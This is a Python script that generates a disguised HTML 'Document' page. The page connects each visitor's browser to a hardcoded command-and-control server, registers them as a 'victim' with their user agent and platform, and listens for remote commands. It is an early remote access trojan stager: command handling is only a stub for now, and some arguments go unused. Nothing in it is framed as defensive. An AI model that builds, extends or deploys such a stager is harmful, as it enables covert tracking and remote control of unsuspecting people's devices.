import sys
import os
import random
import string

def generate_random_name(length=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def inject_payload(input_file_path, target_url, output_file_path):
    # Read original file content (optional, but good for structure)
    try:
        with open(input_file_path, 'rb') as f:
            content = f.read()
    except Exception:
        content = b""

    # HARDCODED SOCKET URL FOR YOUR RENDER BACKEND
    # This ensures the generated payload always points to your live server
    socket_io_url = "wss://auto-rat-backend.onrender.com"
    
    # Create a unique filename
    random_name = generate_random_name()
    
    # Construct the payload content (HTML wrapper with JS agent)
    payload_content = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Document</title>
    <style>
        body {{ margin: 0; padding: 0; background: transparent; }}
        .loader {{ width: 50px; height: 50px; border: 3px solid #f3f3f3; border-top: 3px solid #3498db; border-radius: 50%; animation: spin 2s linear infinite; margin: 50px auto; }}
        @keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
    </style>
</head>
<body>
    <div class="loader"></div>
    
    <!-- Load Socket.IO Client Library -->
    <script src="https://cdnjs.cloudflare.com/ajax/libs/socket.io/4.7.2/socket.io.min.js"></script>
    
    <script>
        // Connect to your Render Backend
        const socket = io("{socket_io_url}");

        socket.on('connect', () => {{
            console.log("Connected to C2");
            // Send device info to the backend
            socket.emit('register-victim', {{
                name: navigator.userAgent || "Unknown Device",
                os: navigator.platform || "Unknown OS",
                ip: "Auto-detected"
            }});
        }});

        socket.on('disconnect', () => {{
            console.log("Disconnected from C2");
        }});

        socket.on('receive-command', (data) => {{
            console.log("Command received:", data.command);
            // You can add execution logic here later
            // For now, we just log it
            alert("Command Received: " + data.command);
        }});
    </script>
</body>
</html>"""

    # Write the payload to the output file
    with open(output_file_path, 'w', encoding='utf-8') as f:
        f.write(payload_content)
        
    print(f"Injected payload saved to {output_file_path}")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python inject_payload.py <input_file> <target_url> <output_file>")
        sys.exit(1)
    
    input_file = sys.argv[1]
    target_url = sys.argv[2]
    output_file = sys.argv[3]
    
    inject_payload(input_file, target_url, output_file)
